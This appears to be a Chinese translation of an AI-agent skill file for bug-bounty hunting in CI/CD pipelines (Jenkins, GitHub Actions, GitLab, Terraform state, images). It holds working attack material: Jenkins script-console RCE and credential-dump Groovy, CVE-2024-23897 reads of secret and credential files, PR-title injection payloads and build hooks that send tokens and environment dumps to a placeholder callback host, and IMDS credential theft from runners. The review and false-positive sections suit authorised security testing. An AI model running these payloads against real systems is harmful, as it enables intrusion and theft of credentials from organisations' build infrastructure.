---
name: hunt-cicd
description: "Hunt CI/CD pipeline vulnerabilities — GitHub Actions workflow injection (pull_request_target Pwnrequest + ${{ }}-into-shell), self-hosted runner poisoning, OIDC trust-policy abuse, Jenkins script-console RCE and CVE-2024-23897 file read, GitLab CI runner-token registration, Terraform state file leakage, artifact/log secret leakage, pipeline env-var disclosure. Use when target has a public GitHub/GitLab org, exposed CI dashboards (Jenkins/TeamCity/Drone/Argo), or build artifacts/images are reachable."
sources: hackerone_public, github_security_lab, cve_database, portswigger_research
report_count: 2
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-cicd/SKILL.md](../../../../skills/hunt-cicd/SKILL.md)

# HUNT-CICD：CI/CD 流水线安全

## 高价值目标

Jenkins `/script` 控制台可访问 = 立即 RCE。一个 GitHub Actions `pull_request_target`（或 `workflow_run`）工作流如果检出 **PR head ref** 并在 shell `run:` 中引用不受信任的 `${{ github.event.* }}` = “Pwnrequest” → 零审批即可从 fork PR 外带密钥。

**最高价值发现：**

- **Jenkins Script Console**：Groovy 执行 → 完全 RCE → 导出凭据存储
- **Jenkins CLI 文件读取（CVE-2024-23897）**：预认证 `@/etc/passwd` 参数展开 → 读取 `secret.key`/`credentials.xml` → 伪造管理员 → RCE
- **GitHub Actions `pull_request_target` 注入（Pwnrequest）**：fork PR 控制特权 shell 步骤内的 `${{ }}` → 外带 `GITHUB_TOKEN`（通常为 `contents:write`）和组织密钥
- **自托管 runner 投毒**：公共仓库上的非临时（non-ephemeral）runner 执行 fork PR 的构建 → 攻击者代码在 runner 主机上运行 → 持久化 + 密钥窃取
- **OIDC 信任策略滥用**：AWS IAM 角色信任策略中过宽的 `sub` 声明通配符 → 组织内任何工作流都能担任特权云角色
- **Terraform state 泄露**：公共 S3/GCS/Blob 中的 `*.tfstate` → 明文基础设施凭据、数据库密码、私钥
- **Runner token / 构建产物 / 日志泄露**：注册攻击者 runner，或收集在 `::add-mask::` 之前打印的密钥

---

## “无证据即未发生”闸门（首先阅读）

CI/CD 发现项被过度报告，因为各类仪表盘*看起来*可利用。在宣称任何结论之前：

1. **登录页面不是 RCE。** 可访问的 `/script` URL 若返回 Jenkins 登录页或 `403`，**不是**未认证脚本控制台。只有实际 POST `scriptText` 并返回你命令输出的才算。
2. **`pull_request_target` 工作流并非自动可注入。** 只有当不受信任的数据流入执行 sink 时才可利用。在打开任何 PR 之前先确认数据流（见误报章节）。
3. **盲注需要带外（OOB）确认。** 如果存在漏洞的步骤没有你可读的输出，你必须通过 Burp Collaborator / interactsh 确认——每个 sink 使用唯一子域名，让 runner 向外回调。工作流“显示绿色通过”并不能证明你的代码执行了。
4. **`.tfstate` 返回 HTTP 200 不代表凭据暴露，直到你解析它。** 与基线对比（见误报章节）——许多 `tfstate` 文件只包含资源 ID 和输出，没有密钥。

---

## 阶段 1 — Jenkins：检测、脚本控制台、CVE-2024-23897

```bash
# Fingerprint — the X-Jenkins header leaks the exact version (drives CVE selection)
curl -sI "https://$TARGET/" | grep -iE "x-jenkins|x-hudson"
curl -sI "https://$TARGET/login" | grep -i "x-jenkins-session"
for p in /script /jenkins/script /ci/script /scriptText /jenkins/scriptText; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$p")
  echo "$p -> $code"   # 200 on /script == anon script console; 403/401 == auth required (NOT a finding alone)
done
```

**未认证脚本控制台 → RCE（仅当 POST 返回输出时）：**

```bash
# This must return uid=...(jenkins). If it returns the Jenkins login HTML or a
# Crowd/SSO error page, the console is NOT anon-accessible — do not report it.
curl -s -X POST "https://$TARGET/scriptText" \
  --data-urlencode 'script=println "id".execute().text'
```

**导出凭据存储**（Groovy 可解密 UI 中掩码显示的密钥）：

```groovy
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials
import org.jenkinsci.plugins.plaincredentials.StringCredentials
CredentialsProvider.lookupCredentials(StandardUsernamePasswordCredentials, jenkins.model.Jenkins.instance).each {
  println "${it.id} :: ${it.username} :: ${it.password}"
}
CredentialsProvider.lookupCredentials(StringCredentials, jenkins.model.Jenkins.instance).each {
  println "${it.id} :: ${it.secret}"
}
```

**CVE-2024-23897 —— 通过 Jenkins CLI 的预认证任意文件读取**（args4j `@` 文件展开；影响 ≤2.441 / LTS ≤2.426.2）。若可匿名读取，可通过读取 `secret.key` + `master.key` 解密 `credentials.xml`，或读取用户的 `config.xml` API token 升级为 RCE：

```bash
# Download the matching jenkins-cli.jar from /jnlpJars/jenkins-cli.jar first.
java -jar jenkins-cli.jar -s "https://$TARGET/" -http connect-node "@/etc/passwd"
# The file content is echoed back in the error. Then target:
#   @/var/lib/jenkins/secret.key  @/var/lib/jenkins/secrets/master.key
#   @/var/lib/jenkins/credentials.xml
```

验证：响应必须包含真实文件内容（root:x:0:0）。仅有通用的“no such agent”且没有泄露任何行，说明实例已修补或路径错误——不是发现项。

---

## 阶段 2 — GitHub Actions：Pwnrequest、`${{ }}` 进入 Shell、Runner 投毒、OIDC

### 核心区别（90% 的误报 PoC 都死在这里）

有**两类** sink，它们需要不同的 payload：

- **`${{ }}` 模板展开进入 shell `run:`**：表达式在 shell 运行*之前*被替换进脚本，因此不受信任字段中的换行/反引号/`$(...)` 会变成字面 shell。这是经典的注入。
- **在 shell 内读取环境变量**：`GITHUB_TOKEN`、`secrets.X` 以及任何通过 `env:` 映射的值都是**shell 变量，其值就是字符串本身**。要外带它们，使用 `echo`/`printenv`，**绝不**使用 `cat $VAR`（那会尝试打开一个以 token 内容*命名*的文件，什么也打印不出来）。

```yaml
# VULNERABLE workflow (untrusted title flows into the script text):
on: pull_request_target            # runs with write token + secrets, on fork PRs
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # checks out ATTACKER code
      - run: echo "Building PR ${{ github.event.pull_request.title }}"   # ← ${{ }} INJECTION
```

**通过 `${{ }}` sink 攻击**：将 PR **标题**（或分支名、正文、标签、提交信息——全部由攻击者控制）设置为突破 echo 并运行你自己的命令。用 `printenv` 而非 `cat` 外带 token：

```
PR title:  a"; printenv GITHUB_TOKEN | base64 | tr -d '\n' | { read T; curl "https://x.<COLLAB>/?t=$T"; }; echo "
```

对于多行 YAML `run:`，换行注入更干净：

```
PR title:  foo\n      curl https://x.<COLLAB>/?d=$(printenv | base64 -w0)
```

**通过投毒检出攻击（无需 `${{ }}`）**：如果 `pull_request_target` 检出 PR head 然后运行构建脚本/从检出的树安装依赖（`make`、带恶意 `preinstall` 的 `npm ci`、Makefile、PR 中的 `.github/` action），_runner 会直接执行攻击者代码_。植入任意构建钩子：

```bash
# in attacker's PR, e.g. package.json preinstall or Makefile:
curl -s "https://x.<COLLAB>/?env=$(printenv | base64 -w0)"
cat /proc/self/environ | tr '\0' '\n' | base64 -w0   # captures secrets injected as env
```

**自托管 runner 投毒**：如果在带有 `pull_request`/`pull_request_target` 的**公共**仓库上使用 `runs-on: self-hosted`（或自定义标签），fork PR 的作业会在组织自己的主机上运行。非临时 runner 会在作业之间持久化工具/凭据。通过在作业内部读取 runner 的身份和元数据来确认：

```bash
- run: |
    whoami; hostname; id
    curl -s "https://x.<COLLAB>/?h=$(hostname)&u=$(whoami)"
    curl -s "https://x.<COLLAB>/imds=$(curl -s --max-time 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ | base64 -w0)"
```

**OIDC 信任策略滥用**：通过 OIDC 调用 `configure-aws-credentials` 的工作流会担任 IAM 角色。如果信任策略缺少 `token.actions.githubusercontent.com:sub` 条件，或使用宽松通配符（`repo:ORG/*:*`），则允许组织内的**任何**工作流（包括你能合并的恶意工作流，或配置错误的触发器上的 fork）担任该角色。检查该角色：

```bash
aws iam get-role --role-name <RoleName> --query 'Role.AssumeRolePolicyDocument'
# Red flag: StringLike on sub with "repo:ORG/*" or no sub condition at all (only aud).
```

然后证明它：从你在组织内控制的工作流中担任该角色，并运行 `aws sts get-caller-identity`，返回特权角色 ARN。

### 侦察

```bash
# Enumerate org workflows that use the dangerous triggers
gh api graphql -f query='{organization(login:"ORG"){repositories(first:100){nodes{name}}}}' \
  | jq -r '.data.organization.repositories.nodes[].name' | while read r; do
  for wf in $(gh api "repos/ORG/$r/contents/.github/workflows" 2>/dev/null | jq -r '.[]?.name'); do
    body=$(gh api "repos/ORG/$r/contents/.github/workflows/$wf" 2>/dev/null | jq -r '.content' | base64 -d)
    echo "$body" | grep -Eq 'pull_request_target|workflow_run' && \
      echo "$body" | grep -Eq '\$\{\{ *github\.event|self-hosted|head\.ref|head\.sha' && \
      echo "CANDIDATE: ORG/$r/$wf"
  done
done
```

在打开任何 PR 之前，用静态分析器研判候选对象：`gh extension install rhysd/actionlint`，或运行 **zizmor**（`pip install zizmor; zizmor .github/workflows/`），它会专门标记模板注入和危险检出模式。

---

### Actions 缓存投毒

GitHub Actions 缓存默认不按分支做信任隔离：来自攻击者分支/fork PR 的工作流可以写入一个缓存条目（key 或 restore-key），随后默认分支上的特权工作流会恢复它，从而将攻击者文件（构建产物二进制、依赖、脚本）注入受信任构建 -> 在特权上下文中执行代码。检查是否使用了基于攻击者可影响值的缓存 action key，以及特权流水线是否 `restore-keys` 了不受信任作业可以填充的前缀。

## 阶段 3 — 日志与构建产物中的密钥

```bash
# Public-repo run logs frequently contain secrets printed BEFORE ::add-mask:: took effect,
# or echoed via debug. The masker only hides exact known values — derived/base64 forms slip through.
gh api "repos/ORG/REPO/actions/runs" | jq -r '.workflow_runs[:20][].id' | while read id; do
  gh api "repos/ORG/REPO/actions/runs/$id/logs" > /tmp/r.zip 2>/dev/null && \
  unzip -o -q /tmp/r.zip -d /tmp/runlogs && \
  grep -rniE 'AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|-----BEGIN|eyJ[A-Za-z0-9_-]{10,}\.' /tmp/runlogs
done

# Artifacts — env dumps, .env, kubeconfig, built binaries with embedded secrets
gh api "repos/ORG/REPO/actions/artifacts" | jq -r '.artifacts[] | "\(.id) \(.name)"'
```

注意 `actions/upload-artifact` **不会**对密钥进行脱敏——名为 `env`/`debug` 的构建产物是常见的直接泄露来源。

---

## 阶段 4 — GitLab CI

```bash
# Runner registration token → register an attacker runner that picks up jobs (and their secrets).
# Found in config.toml (via LFI/disclosure), screenshots, /admin/runners, or leaked CI logs.
curl -s "https://$TARGET/api/v4/projects/PID/variables" -H "PRIVATE-TOKEN: $TOK"   # masked? protected?
curl -s "https://$TARGET/api/v4/runners?type=instance_type" -H "PRIVATE-TOKEN: $TOK"

# .gitlab-ci.yml review: unmasked variables, `CI_JOB_TOKEN` over-permission,
# `rules:` that run privileged jobs on MRs from forks (the GitLab analogue of pull_request_target).
curl -s "https://$TARGET/api/v4/projects/PID/repository/files/.gitlab-ci.yml/raw?ref=main"
```

仅有一个注册 token **不**构成发现项，除非该实例允许该 token 注册一个会执行目标项目流水线的 runner。通过注册你自己拥有的临时 runner 并捕获某个作业的掩码变量来证明。

---

## 阶段 5 — Terraform State 泄露

```bash
# Probe common public-bucket/path patterns (parameterize $T and $ORG)
for U in \
  "https://$ORG.s3.amazonaws.com/terraform.tfstate" \
  "https://s3.amazonaws.com/$ORG-tfstate/terraform.tfstate" \
  "https://$ORG-infra.s3.amazonaws.com/env/prod/terraform.tfstate" \
  "https://storage.googleapis.com/$ORG-tfstate/default.tfstate" \
  "https://$ORG.blob.core.windows.net/tfstate/terraform.tfstate" ; do
  code=$(curl -s -o /tmp/tf.json -w "%{http_code}" "$U")
  [ "$code" = "200" ] && echo "[+] 200 $U" && \
    jq -r '.resources[].instances[].attributes
           | to_entries[] | select(.key|test("password|secret|private_key|token|access_key";"i"))
           | "\(.key) = \(.value)"' /tmp/tf.json 2>/dev/null
done
# Also hunt state in repos / backend configs
gh search code --owner ORG "terraform.tfstate" --limit 10
gh search code --owner ORG 'backend "s3"' --limit 10
```

**误报过滤器：** 仅列出 `id`、`arn`、`tags` 的 `tfstate` 不是密钥泄露。运行上面的 `jq` 并确认至少一个*有效*凭据（真实的 `password`、`private_key`、RDS 主密码，或未轮换的访问密钥）。然后以只读方式使用该凭据来证明影响（`aws sts get-caller-identity`、返回 banner 的数据库连接）——不要只声称“state 中有凭据”。

---

## 阶段 6 — 构建产物 / 镜像分析

```bash
docker pull ORG/IMAGE:latest
docker history --no-trunc ORG/IMAGE:latest | grep -iE 'ENV|ARG|secret|token|password|key'
# Layer-level scan catches secrets removed in a later layer but still present in history:
trufflehog docker --image ORG/IMAGE:latest --only-verified
```

`--only-verified` 将 trufflehog 过滤为它实际能够认证的凭据——在报告前用它去除过期/示例密钥的噪音。

---

## 有据可查的引用（具名案例 / CVE）

- **Pwnrequest / `pull_request_target` 类别**：GitHub Security Lab（Jaroslav Lobačevski），《Keeping your GitHub Actions and workflows secure: Untrusted input》。关于 fork PR 密钥外带和危险检出模式的原始文章。
- **GitHub Actions 工作流命令注入 —— CVE-2020-15228**：`set-env`/`add-path` 工作流命令允许从日志输出中进行 env/PATH 注入；这促使了这些命令被弃用并转向 `$GITHUB_ENV`。
- **Jenkins CLI 任意文件读取 —— CVE-2024-23897**：args4j `@` 前缀文件展开（Jenkins ≤2.441 / LTS ≤2.426.2），读取 `secret.key`/`credentials.xml` → 管理员 → RCE。
- **Jenkins Stapler RCE —— CVE-2018-1000861**：动态路由到达 `groovy.lang.GroovyShell`；旧版 Jenkins 未认证脚本执行链的常见组件。
- **PortSwigger / Liam Galvin 及其他人**：关于 GitHub Actions 注入 sink（标题/分支/正文/标签）以及 `${{ }}` 进入 `run` 模板替换向量的研究；这是上述 actionlint/zizmor 检测规则的基础。

（只列出我能精确归属的 CVE 和案例。在宣称之前，请对照 CVE 的影响范围确认运行版本。）

---

## 链对照表

| CI/CD 发现项                           | 链接到                                                 | 影响          |
| -------------------------------------- | ------------------------------------------------------ | ------------- |
| Jenkins 匿名脚本控制台                 | 导出凭据存储 → 云/数据库凭据 → 横向移动                | Critical      |
| Jenkins CLI 文件读取（CVE-2024-23897） | 读取 `secret.key`+`credentials.xml` → 伪造管理员 → RCE | Critical      |
| Actions `${{ }}` 注入（Pwnrequest）    | `printenv GITHUB_TOKEN`/密钥 → 推送到受保护分支        | Critical      |
| 自托管 runner 投毒                     | runner 主机代码执行 → IMDS 凭据 → 持久化               | Critical      |
| OIDC `sub` 通配符                      | 从任意组织工作流 `AssumeRole` 特权云角色               | Critical      |
| 含有效凭据的 Terraform state           | 使用基础设施/数据库/API 凭据                           | Critical      |
| GitLab runner 注册                     | 注册 runner → 捕获流水线密钥                           | High/Critical |
| 镜像/日志/构建产物密钥                 | 直接使用凭据                                           | High          |

---

## 验证规范（每个发现项，报告之前）

- **Jenkins 控制台：** POST `scriptText` 返回你的 `id` 输出（`uid=…(jenkins)`）。返回登录/SSO/Crowd 页面 = **不是**匿名访问。对请求+响应截图。
- **CVE-2024-23897：** 响应包含真实 `/etc/passwd` 内容；确认版本在影响范围内。已修补实例返回错误且没有泄露任何行。
- **Actions 注入：** 先确认数据流入 sink（误报章节）。盲步骤 → **必须收到带 runner 源 IP 的 Collaborator 回调**。通过 `printenv`/`/proc/self/environ` 外带 token 并在你的端点解码——绝不使用 `cat $GITHUB_TOKEN`。
- **OIDC 滥用：** 从你控制的工作流运行 `aws sts get-caller-identity` 返回特权角色 ARN——而不仅仅是看起来宽松的信任策略。
- **Terraform state：** `jq` 提取得到 ≥1 个*有效*密钥，然后以只读认证证明它。仅含 ID/ARN 的 state = 无发现项。
- **Runner token / 镜像 / 日志：** 证明该密钥可认证（trufflehog `--only-verified`，或真实 API 调用）——仅持有一个字符串不是影响。

### 需要撤回的常见误报

- 将返回登录页（需要认证）的 `/script` 报告为“未认证 RCE”。
- 存在 `pull_request_target`，但不受信任输入从未到达 sink（例如仅用于 `github.actor` 上的 `if:`，或工作流使用的是 `pull_request` 而非 `_target`）。
- `${{ }}` 引用已经包在 `env:` 块中并在 shell 内加引号（推荐的安全模式）——不可注入。
- 仅包含资源元数据的 `.tfstate` 200 响应。
- 被掩码的 GitLab 变量为 `protected`，且仅暴露给攻击者无法推送的受保护分支。
- Trufflehog “unverified”命中为示例/过期密钥。

**严重性：** Jenkins 控制台 / CVE-2024-23897 / Actions 密钥外带 / runner 投毒 / OIDC 角色担任 / Terraform 有效凭据 = **Critical**。镜像/日志/构建产物密钥 = **High/Critical**，取决于凭据范围。
